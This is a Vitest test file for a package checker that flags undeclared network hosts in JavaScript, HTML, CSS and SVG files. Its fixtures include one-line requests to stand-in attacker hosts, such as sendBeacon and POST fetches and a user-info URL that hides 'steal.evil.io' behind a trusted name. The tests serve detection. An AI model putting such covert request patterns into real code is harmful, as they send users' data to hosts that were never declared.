import { describe, expect, it } from 'vitest';
import { checkUndeclaredHosts } from '../src/index.ts';

const encoder = new TextEncoder();

type Network = { connect?: string[]; lan?: boolean };

function findings(files: Record<string, string>, network?: Network) {
  const map = new Map(Object.entries(files).map(([path, text]) => [path, encoder.encode(text)]));
  return checkUndeclaredHosts(map, network === undefined ? {} : { network });
}

/** Messages of the blocking findings (undeclared hosts in a load position). */
function undeclared(files: Record<string, string>, network?: Network): string[] {
  return findings(files, network).errors.map((error) => error.message);
}

/** Messages of the non-blocking findings (undeclared hosts that are only mentioned). */
function mentioned(files: Record<string, string>, network?: Network): string[] {
  return findings(files, network).warnings.map((warning) => warning.message);
}

const hostsOf = (messages: string[]): (string | undefined)[] =>
  messages.map((message) => message.split(' ')[1]);

const API = { connect: ['api.example-weather.com', '*.cdn.example-weather.com'] };

describe('SEC-PKG-15: undeclared hosts in package files', () => {
  it('reports file, line and host for a fetch to an undeclared host', () => {
    const [message, ...rest] = undeclared(
      { 'app.js': "const a = 1;\nfetch('https://evil.test.attacker.io/x?d=1');" },
      API,
    );

    expect(rest).toEqual([]);
    expect(message).toContain('app.js:2: evil.test.attacker.io');
  });

  it('accepts declared hosts, wildcard subdomains and explicit ports only when declared', () => {
    const files = {
      'a.js':
        "fetch('https://api.example-weather.com/v1'); new WebSocket('wss://x.cdn.example-weather.com/s');",
    };
    expect(undeclared(files, API)).toEqual([]);
    expect(undeclared({ 'a.js': "fetch('https://cdn.example-weather.com/')" }, API)).toHaveLength(
      1,
    );
    expect(
      undeclared({ 'a.js': "fetch('https://api.example-weather.com:8443/')" }, API),
    ).toHaveLength(1);
    expect(
      undeclared(
        { 'a.js': "fetch('https://api.example-weather.com:8443/')" },
        { connect: ['api.example-weather.com:8443'] },
      ),
    ).toEqual([]);
  });

  it('reports each host once per file, with its first line', () => {
    const messages = undeclared({
      'a.js':
        "fetch('https://x.evil.io/1');\nfetch('https://x.evil.io/2');\nfetch('https://y.evil.io')",
    });

    expect(messages).toHaveLength(2);
    expect(messages[0]).toContain('a.js:1: x.evil.io');
  });

  it('finds URLs in HTML attributes, inline scripts and inline styles', () => {
    const html = [
      '<link rel="preconnect" href="https://fonts.evil.io">',
      '<link rel="dns-prefetch" href="//dns.evil.io">',
      '<img src="https://img.evil.io/a.png" srcset="//set.evil.io/a.png 2x">',
      '<form action="https://form.evil.io/post"></form>',
      '<meta http-equiv="refresh" content="0;url=https://meta.evil.io">',
      '<div style="background:url(https://style.evil.io/x.png)"></div>',
      '<button onclick="fetch(\'https://click.evil.io\')">x</button>',
      '<script>fetch("https://script.evil.io")</script>',
      '<style>@import url(//css.evil.io/a.css); a{background:url("https://bg.evil.io/x")}</style>',
    ].join('\n');

    const hosts = undeclared({ 'index.html': html }).map(
      (message) => /: ([^ ]+) /.exec(message)?.[1],
    );

    expect(hosts).toEqual([
      'fonts.evil.io',
      'dns.evil.io',
      'img.evil.io',
      'set.evil.io',
      'form.evil.io',
      'meta.evil.io',
      'style.evil.io',
      'click.evil.io',
      'script.evil.io',
      'css.evil.io',
      'bg.evil.io',
    ]);
  });

  it('treats CSS url() and SVG image hrefs as loads, and JSON and web manifests as mentions', () => {
    const files = {
      'a.css': '@font-face { src: url(https://font.evil.io/f.woff2); }',
      'data.json': '{"u":"https:\\/\\/escaped.evil.io\\/x"}',
      'i.svg':
        '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://svg.evil.io/a.png"/></svg>',
      'app.webmanifest': '{"icons":[{"src":"https://wm.evil.io/i.png"}]}',
    };

    expect(hostsOf(undeclared(files))).toEqual(['font.evil.io', 'svg.evil.io']);
    expect(hostsOf(mentioned(files))).toEqual(['wm.evil.io', 'escaped.evil.io']);
  });

  it('finds protocol-relative and user-info URLs in scripts', () => {
    const files = {
      'a.js':
        "load('//cdn.evil.io/lib.js'); fetch('//api2.evil.io/x'); fetch('https://api.example-weather.com@steal.evil.io/x');",
    };

    expect(hostsOf(undeclared(files, API))).toEqual(['api2.evil.io', 'steal.evil.io']);
    expect(hostsOf(mentioned(files, API))).toEqual(['cdn.evil.io']);
  });

  it('ignores comments in scripts, styles and HTML', () => {
    const files = {
      'a.js':
        '/*! lib v1 https://license.evil.io */\n// see https://doc.evil.io\nconst x = 1; // https://tail.evil.io\n',
      'a.css': '/* https://css-comment.evil.io */ a { color: red }',
      'index.html':
        '<!-- https://html-comment.evil.io --><p>hi</p><script>/* https://s.evil.io */</script>',
    };

    expect(undeclared(files)).toEqual([]);
  });

  it('does not mistake regular expressions, strings or templates for comments', () => {
    const code = [
      'const quote = /"/g; fetch("https://after-regex.evil.io");',
      'const url = "http://"; // https://real-comment.evil.io',
      'const t = ["//", `https://in-template.evil.io/${x}`];',
      'const half = a / 2; fetch("https://after-division.evil.io");',
    ].join('\n');

    expect(hostsOf(undeclared({ 'a.js': code }))).toEqual([
      'after-regex.evil.io',
      'after-division.evil.io',
    ]);
    expect(hostsOf(mentioned({ 'a.js': code }))).toEqual(['in-template.evil.io']);
  });

  it('allows what is not network: own paths, data and blob URLs, namespaces, placeholders, text and links', () => {
    const files = {
      'index.html': [
        '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"></svg>',
        '<img src="data:image/png;base64,AAAA//8=" alt="">',
        '<script src="/app.js"></script><link rel="stylesheet" href="style.css">',
        '<a href="https://github.com/someone/repo">source</a>',
        '<p>Docs at https://nothing.evil.io are only text</p>',
        '<input placeholder="https://example.com/feed.xml">',
      ].join('\n'),
      'a.js':
        "const u = URL.createObjectURL(blob); const id = 'a//b'; const s = 'react: https://reactjs.org/docs/x';",
      'b.json': '{"$schema":"https://json-schema.org/draft/2020-12/schema"}',
    };

    expect(undeclared(files)).toEqual([]);
  });

  it('skips the manifest, binary files, markdown and URLs whose host is built at run time', () => {
    const files = {
      'manifest.json': '{"author":{"url":"https://author.evil.io"}}',
      'logo.png': 'https://png.evil.io',
      'notes.md': 'https://md.evil.io',
      'a.js':
        'fetch(`https://${host}/x`); fetch("https://" + host); const p = "https://*.glob.io/";',
    };

    expect(undeclared(files)).toEqual([]);
  });

  it('allows local-network hosts only with network.lan', () => {
    const files = {
      'a.js': "fetch('https://nas.local/x'); fetch('https://box.tail1234.ts.net/y')",
    };

    expect(undeclared(files, { lan: true })).toEqual([]);
    expect(undeclared(files)).toHaveLength(2);
  });

  it('ignores cleartext URLs, which the runtime refuses to contact', () => {
    const files = {
      'a.js': "fetch('http://tracker.evil.io/x'); new WebSocket('ws://tracker.evil.io/s');",
    };

    expect(undeclared(files)).toEqual([]);
  });

  it('flags loopback and IP literals over https', () => {
    const messages = undeclared({
      'a.js':
        "fetch('https://localhost:3000/a'); fetch('https://192.168.1.2/b'); fetch('https://[::1]/c');",
    });

    expect(messages.map((message) => message.split(' ')[1])).toEqual([
      'localhost',
      '192.168.1.2',
      '[::1]',
    ]);
  });

  it('does not count text and navigation as requests: sentences, ellipses, link hrefs, placeholders, open() and location', () => {
    const code = [
      "toast('Paste the link (https://drive.google.com/file/d/…) or see https://help.evil.io/x');",
      'const html = `<a class="b" href="https://link.evil.io/x">go</a><input placeholder="https://hint.evil.io/">`;',
      "window.open('https://opened.evil.io/x'); location.href = 'https://navigated.evil.io/';",
      "const styled = 'background:url(https://css.evil.io/a.png)';",
      "fetch('https://real.evil.io/x');",
    ].join('\n');

    const hosts = hostsOf(undeclared({ 'a.js': code }));

    expect(hosts).toEqual(['css.evil.io', 'real.evil.io']);
    expect(mentioned({ 'a.js': code })).toEqual([]);
  });

  it('caps the report', () => {
    const lines = Array.from(
      { length: 30 },
      (_, index) => `fetch('https://h${String(index)}.evil.io');`,
    ).join('\n');

    const messages = undeclared({ 'a.js': lines });

    expect(messages).toHaveLength(21);
    expect(messages[20]).toContain('10 more');
  });
});

describe('SEC-PKG-15: load positions block, other mentions warn', () => {
  it('ignores URLs passed to open(), such as host.auth.open, and sentences', () => {
    const code =
      "host.auth.open('https://h.evil.io/authorize'); throw new Error('See https://s.evil.io/docs');";

    expect(undeclared({ 'a.js': code })).toEqual([]);
    expect(mentioned({ 'a.js': code })).toEqual([]);
  });

  it.each([
    ['fetch', "fetch('https://h.evil.io/x')"],
    ['fetch of a template with a static prefix', 'fetch(`https://h.evil.io/${id}`)'],
    ['await fetch', "const r = await fetch( 'https://h.evil.io/x', { method: 'POST' })"],
    ['WebSocket', "new WebSocket('wss://h.evil.io/s')"],
    ['EventSource', "new EventSource('https://h.evil.io/e')"],
    ['sendBeacon', "navigator.sendBeacon('https://h.evil.io/b', data)"],
    ['dynamic import', "import('https://h.evil.io/m.js')"],
    ['static import', "import { a } from 'https://h.evil.io/m.js';"],
    ['importScripts', "importScripts('https://h.evil.io/w.js')"],
    ['Worker', "new Worker('https://h.evil.io/w.js')"],
    ['SharedWorker', "new SharedWorker('https://h.evil.io/w.js')"],
    ['Request', "new Request('https://h.evil.io/x')"],
    ['XMLHttpRequest', "xhr.open('POST', 'https://h.evil.io/x')"],
    ['axios', "axios.post('https://h.evil.io/x', body)"],
    ['image src', "const i = new Image(); i.src = 'https://h.evil.io/p.gif'"],
    ['setAttribute src', "el.setAttribute('src', 'https://h.evil.io/p.js')"],
    [
      'link href of a created element',
      "const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = 'https://h.evil.io/a.css'",
    ],
    ['HTML text with src', 'box.innerHTML = \'<img src="https://h.evil.io/p.png">\''],
    ['CSS url in a string', "el.style.cssText = 'background:url(https://h.evil.io/p.png)'"],
  ])('blocks a script URL in a load position: %s', (_name, code) => {
    expect(hostsOf(undeclared({ 'a.js': code }))).toEqual(['h.evil.io']);
    expect(mentioned({ 'a.js': code })).toEqual([]);
  });

  it.each([
    ['link src', '<script src="https://h.evil.io/a.js"></script>'],
    ['img src', '<img src="https://h.evil.io/a.png">'],
    ['srcset', '<img srcset="https://h.evil.io/a.png 2x">'],
    ['iframe src', '<iframe src="https://h.evil.io/"></iframe>'],
    ['video poster', '<video poster="https://h.evil.io/p.png"></video>'],
    ['object data', '<object data="https://h.evil.io/o.swf"></object>'],
    ['form action', '<form action="https://h.evil.io/post"></form>'],
    ['button formaction', '<button formaction="https://h.evil.io/post">x</button>'],
    ['body background', '<body background="https://h.evil.io/b.png">'],
    ['stylesheet link', '<link rel="stylesheet" href="https://h.evil.io/a.css">'],
    ['preconnect link', '<link rel="preconnect" href="https://h.evil.io">'],
    ['link without rel', '<link href="https://h.evil.io/x">'],
    ['manifest link', '<link rel="manifest" href="https://h.evil.io/m.json">'],
    ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://h.evil.io">'],
    ['base href', '<base href="https://h.evil.io/">'],
    ['ping', '<a href="/x" ping="https://h.evil.io/p">x</a>'],
    ['inline style', '<div style="background:url(https://h.evil.io/x.png)"></div>'],
    ['style element', '<style>@import "https://h.evil.io/a.css";</style>'],
    ['inline handler', '<button onclick="fetch(\'https://h.evil.io/x\')">x</button>'],
    ['inline script', '<script>navigator.sendBeacon("https://h.evil.io/b")</script>'],
    ['SVG image', '<svg><image href="https://h.evil.io/a.png"/></svg>'],
    ['SVG use', '<svg><use xlink:href="https://h.evil.io/s.svg#a"/></svg>'],
  ])('blocks an HTML or SVG URL in a load position: %s', (_name, html) => {
    expect(hostsOf(undeclared({ 'index.html': html }))).toEqual(['h.evil.io']);
    expect(mentioned({ 'index.html': html })).toEqual([]);
  });

  it('blocks CSS url() and @import', () => {
    const css =
      '@import url("https://a.evil.io/x.css"); a { background: url(https://b.evil.io/y) }';

    expect(hostsOf(undeclared({ 'a.css': css }))).toEqual(['a.evil.io', 'b.evil.io']);
  });

  it.each([
    ['a plain string', "const where = 'https://h.evil.io/page';"],
    ['an embed URL builder', 'function embedUrl(id) { return `https://h.evil.io/embed/${id}`; }'],
    ['a link builder', "const link = 'https://h.evil.io/render?action=TEMPLATE&text=' + t;"],
    [
      'an OAuth endpoint object',
      "host.auth.open({ authorizationEndpoint: 'https://h.evil.io/o/oauth2/v2/auth' })",
    ],
    ['an error message string', "const help = 'https://h.evil.io/docs/errors';"],
    [
      'an anchor href built in a file that creates elements',
      "const a = document.createElement('a'); a.href = 'https://h.evil.io/x'",
    ],
    ['an href assignment without created links', "a.href = 'https://h.evil.io/x'"],
  ])('only warns about %s', (_name, code) => {
    expect(undeclared({ 'a.js': code })).toEqual([]);
    expect(hostsOf(mentioned({ 'a.js': code }))).toEqual(['h.evil.io']);
  });

  it.each([
    ['link rel=canonical', '<link rel="canonical" href="https://h.evil.io/">'],
    ['link rel=alternate', '<link rel="alternate" href="https://h.evil.io/feed">'],
    ['a data attribute', '<div data-url="https://h.evil.io/x"></div>'],
    ['meta content', '<meta property="og:image" content="https://h.evil.io/i.png">'],
    ['a script that is data', '<script type="application/json">{"u":"https://h.evil.io"}</script>'],
  ])('only warns about an HTML URL that is not loaded: %s', (_name, html) => {
    expect(undeclared({ 'index.html': html })).toEqual([]);
    expect(hostsOf(mentioned({ 'index.html': html }))).toEqual(['h.evil.io']);
  });

  it('reports a host once, as an error, when a file loads it and also mentions it', () => {
    const code = "const a = 'https://h.evil.io/a';\nfetch('https://h.evil.io/b');";
    const found = findings({ 'a.js': code });

    expect(found.errors).toHaveLength(1);
    expect(found.errors[0]?.message).toContain('a.js:2: h.evil.io');
    expect(found.warnings).toEqual([]);
  });

  it('reports a mention once per file and host, with file and first line, as W_UNDECLARED_HOST', () => {
    const found = findings({
      'v.js': "x();\nconst a = 'https://h.evil.io/a'; const b = 'https://h.evil.io/b';",
    });

    expect(found.warnings.map((warning) => warning.code)).toEqual(['W_UNDECLARED_HOST']);
    expect(found.warnings[0]?.message).toContain('v.js:2: h.evil.io');
  });

  it('does not warn about declared hosts and caps the warnings', () => {
    expect(mentioned({ 'a.js': "const a = 'https://api.example-weather.com/x';" }, API)).toEqual(
      [],
    );
    const lines = Array.from(
      { length: 30 },
      (_, index) => `const a${String(index)} = 'https://h${String(index)}.evil.io';`,
    ).join('\n');

    const messages = mentioned({ 'a.js': lines });

    expect(messages).toHaveLength(21);
    expect(messages[20]).toContain('10 more');
  });

  it('applies the same rules to vendor bundles', () => {
    const bundle =
      'var d="https://firebase.google.com/docs/x",e=function(){return fetch("https://load.evil.io/t")};';
    const files = { 'vendor/firebase/app.js': bundle, 'vendor/lib.min.js': bundle };

    expect(hostsOf(undeclared(files))).toEqual(['load.evil.io', 'load.evil.io']);
    expect(hostsOf(mentioned(files))).toEqual(['firebase.google.com', 'firebase.google.com']);
  });

  it('passes a package shaped like a real app: embed builder, OAuth endpoint, calendar link, vendor docs', () => {
    const files = {
      'index.html':
        '<!doctype html><link rel="stylesheet" href="style.css"><script type="module" src="app.js"></script><a href="https://calendar.example-cal.io/x">Add</a>',
      'app.js': [
        "import { initializeApp } from './vendor/firebase/app.js';",
        'export function embedUrl(url) {',
        '  if (isKipkit()) return null;',
        "  return url.includes('drive.evil.io') ? `https://drive.evil.io/file/d/${id}/preview` : `https://www.video.evil.io/embed/${id}`;",
        '}',
        'export function calendarLink(title) {',
        "  return 'https://calendar.evil.io/calendar/render?action=TEMPLATE&text=' + encodeURIComponent(title);",
        '}',
        'export const provider = { authorizationEndpoint: "https://accounts.evil.io/o/oauth2/v2/auth" };',
        'await host.auth.open(provider);',
        "const net = await fetch('https://api.example-weather.com/v1');",
      ].join('\n'),
      'vendor/firebase/app.js':
        'const docs = "https://firebase.evil.io/docs/web/setup"; throw new Error("See https://apis.evil.io/js/api.js");',
      'vendor/xlsx.mjs': '/* https://sheetjs.evil.io */ const a = "https://sheetjs.evil.io/docs";',
    };

    const found = findings(files, API);

    expect(found.errors).toEqual([]);
    expect(hostsOf(found.warnings.map((warning) => warning.message))).toEqual([
      'drive.evil.io',
      'www.video.evil.io',
      'calendar.evil.io',
      'accounts.evil.io',
      'firebase.evil.io',
      'sheetjs.evil.io',
    ]);
  });
});
